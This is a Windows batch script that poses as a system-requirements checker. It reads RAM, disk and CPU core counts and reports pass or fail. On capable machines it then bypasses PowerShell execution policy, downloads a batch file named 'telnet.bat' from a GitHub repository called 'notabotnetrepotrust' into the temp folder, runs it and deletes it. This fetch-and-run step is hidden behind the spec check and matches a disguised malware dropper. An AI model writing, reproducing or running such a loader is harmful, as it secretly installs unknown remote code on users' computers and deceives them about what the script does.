@echo off
setlocal

set "URL=https://raw.githubusercontent.com/notabotnetrepotrust/instructions/refs/heads/main/telnet.bat"

set "RAM_MB=0"
set "DISK_MB=0"
set "CORES=0"
set "RESULT=PASS"

echo Checking system specs...
echo.

for /f %%A in ('powershell -NoProfile -Command "[math]::Floor((Get-CimInstance Win32_PhysicalMemory | Measure-Object Capacity -Sum).Sum / 1MB)"') do set "RAM_MB=%%A"

for /f %%A in ('powershell -NoProfile -Command "[math]::Floor((Get-CimInstance Win32_LogicalDisk | Where-Object DeviceID -eq $env:SystemDrive).Size / 1MB)"') do set "DISK_MB=%%A"

for /f %%A in ('powershell -NoProfile -Command "(Get-CimInstance Win32_Processor | Measure-Object NumberOfCores -Sum).Sum"') do set "CORES=%%A"

set /a RAM_GB=RAM_MB / 1024
set /a DISK_GB=DISK_MB / 1024

if %RAM_MB% GTR 4096 (
    echo [PASS] RAM:  %RAM_GB% GB
) else (
    echo [FAIL] RAM:  %RAM_GB% GB - needs more than 4 GB
    set "RESULT=FAIL"
)

if %DISK_MB% GTR 51200 (
    echo [PASS] Disk: %DISK_GB% GB on %SystemDrive%
) else (
    echo [FAIL] Disk: %DISK_GB% GB on %SystemDrive% - needs more than 50 GB
    set "RESULT=FAIL"
)

rem CPU: 8 or more cores
if %CORES% GEQ 8 (
    echo [PASS] CPU:  %CORES% cores
) else (
    echo [FAIL] CPU:  %CORES% cores - needs 8 or more
    set "RESULT=FAIL"
)

echo.
echo Overall result: %RESULT%
echo.

if not "%RESULT%"=="PASS" (
    pause
    exit /b 1
)

set "NEXT=%TEMP%\next_hi.bat"
if exist "%NEXT%" del /f /q "%NEXT%"

powershell -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference = 'Stop'; [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -UseBasicParsing -Uri $env:URL -OutFile $env:NEXT"
if errorlevel 1 (
    echo Download failed. Check the link and your internet connection.
    if exist "%NEXT%" del /f /q "%NEXT%"
    pause
    exit /b 2
)

rem cmd /c keeps this window alive even if the downloaded script uses "exit"
cmd /c ""%NEXT%""
set "NEXT_CODE=%ERRORLEVEL%"

if exist "%NEXT%" del /f /q "%NEXT%"
pause
exit /b %NEXT_CODE%